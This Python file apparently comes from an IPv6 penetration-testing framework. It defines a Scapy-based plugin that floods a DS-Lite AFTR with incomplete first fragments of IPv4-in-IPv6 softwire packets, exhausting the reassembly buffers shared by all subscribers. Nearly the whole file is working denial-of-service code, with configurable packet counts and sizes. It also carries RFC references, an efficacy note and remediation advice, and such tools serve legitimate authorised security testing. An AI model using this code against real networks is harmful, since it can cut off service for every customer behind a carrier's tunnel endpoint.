"""Softwire reassembly DoS at the AFTR (survey 5.3).

Root cause: when an encapsulated packet exceeds the tunnel MTU the B4 fragments the
OUTER IPv6 packet, and the AFTR MUST reassemble it before it can decapsulate and
translate (RFC 6333 Sec 5.3, Sec 6.3). Reassembly needs per-flow buffering and is
expensive, so a flood of fragmented softwire packets - first fragments that are never
completed - ties up the AFTR's reassembly resources and affects every customer. RFC 6333
says the AFTR SHOULD alert the operator before exhaustion.

Each packet here is a first fragment (M=1, unique Identification) of an outer IPv6
datagram whose Next Header is 4 (IPv4-in-IPv6, the softwire), carrying the start of an
inner IPv4 packet and never completed.
"""
from __future__ import annotations

import random

from scapy.layers.inet import IP, UDP
from scapy.layers.inet6 import IPv6, IPv6ExtHdrFragment
from scapy.packet import Raw

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire

_IPPROTO_IPV4 = 4  # Next Header value for IPv4-in-IPv6


class SoftwireFragDoS(AttackPlugin):
    id = "dslite-softwire-frag-dos"
    name = "DS-Lite softwire reassembly DoS"
    category = "dslite"
    aliases = ("softwire-frag", "dslite-frag")
    description = (
        "Flood the AFTR with incomplete first fragments of outer-IPv6 softwire packets "
        "(Next Header 4), exhausting its reassembly buffers for all subscribers."
    )
    survey_ref = "5.3"
    rfc_refs = ("RFC 6333 Sec 5.3", "RFC 6333 Sec 6.3")
    efficacy = (
        "Only if the AFTR reassembles softwire fragments with bounded buffers and no per-source "
        "reassembly limit; drop-incomplete timers and reassembly caps mitigate."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("aftr", "AFTR softwire IPv6 address (outer destination)",
                         default="2001:db8:a::1"),
            PluginOption("b4", "our B4 IPv6 address (outer source)", default="2001:db8:b4::2"),
            PluginOption("inner-src", "inner IPv4 source", default="192.168.1.100"),
            PluginOption("inner-dst", "inner IPv4 destination", default="203.0.113.1"),
            PluginOption("num", "number of incomplete fragmented datagrams to open",
                         default=1000, type=int),
            PluginOption("size", "fragmentable payload bytes per first fragment (multiple of 8)",
                         default=1280, type=int),
            PluginOption("aftr-mac", "explicit AFTR/next-hop MAC (skips ND resolution)",
                         default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        aftr = ctx.opt("aftr", "2001:db8:a::1")
        b4 = ctx.opt("b4", "2001:db8:b4::2")
        isrc = ctx.opt("inner-src", "192.168.1.100")
        idst = ctx.opt("inner-dst", "203.0.113.1")
        num = max(1, int(ctx.opt("num", 1000)))
        size = max(8, int(ctx.opt("size", 1280)) // 8 * 8)

        # The start of a large inner IPv4 packet; only this first fragment is ever sent.
        inner_head = bytes(IP(src=isrc, dst=idst) / UDP(sport=40000, dport=53) / Raw(b"\x00" * size))[:size]

        nmac = wire.peer_mac(aftr, ctx.interface,
                             sending=ctx.mode.sends_packets, explicit=ctx.opt("aftr-mac"))
        pkts = []
        for _ in range(num):
            frag = IPv6ExtHdrFragment(id=random.getrandbits(32), offset=0, m=1, nh=_IPPROTO_IPV4)
            pkts.append(wire.ether_for(aftr, src_mac, nmac)
                        / IPv6(src=b4, dst=aftr) / frag / Raw(inner_head))
        return pkts

    def remediation(self) -> str:
        return (
            "Bound AFTR reassembly state per subscriber and lower the reassembly timeout; "
            "alert before exhaustion (RFC 6333 Sec 6.3); rate-limit fragmented softwire "
            "traffic per B4."
        )
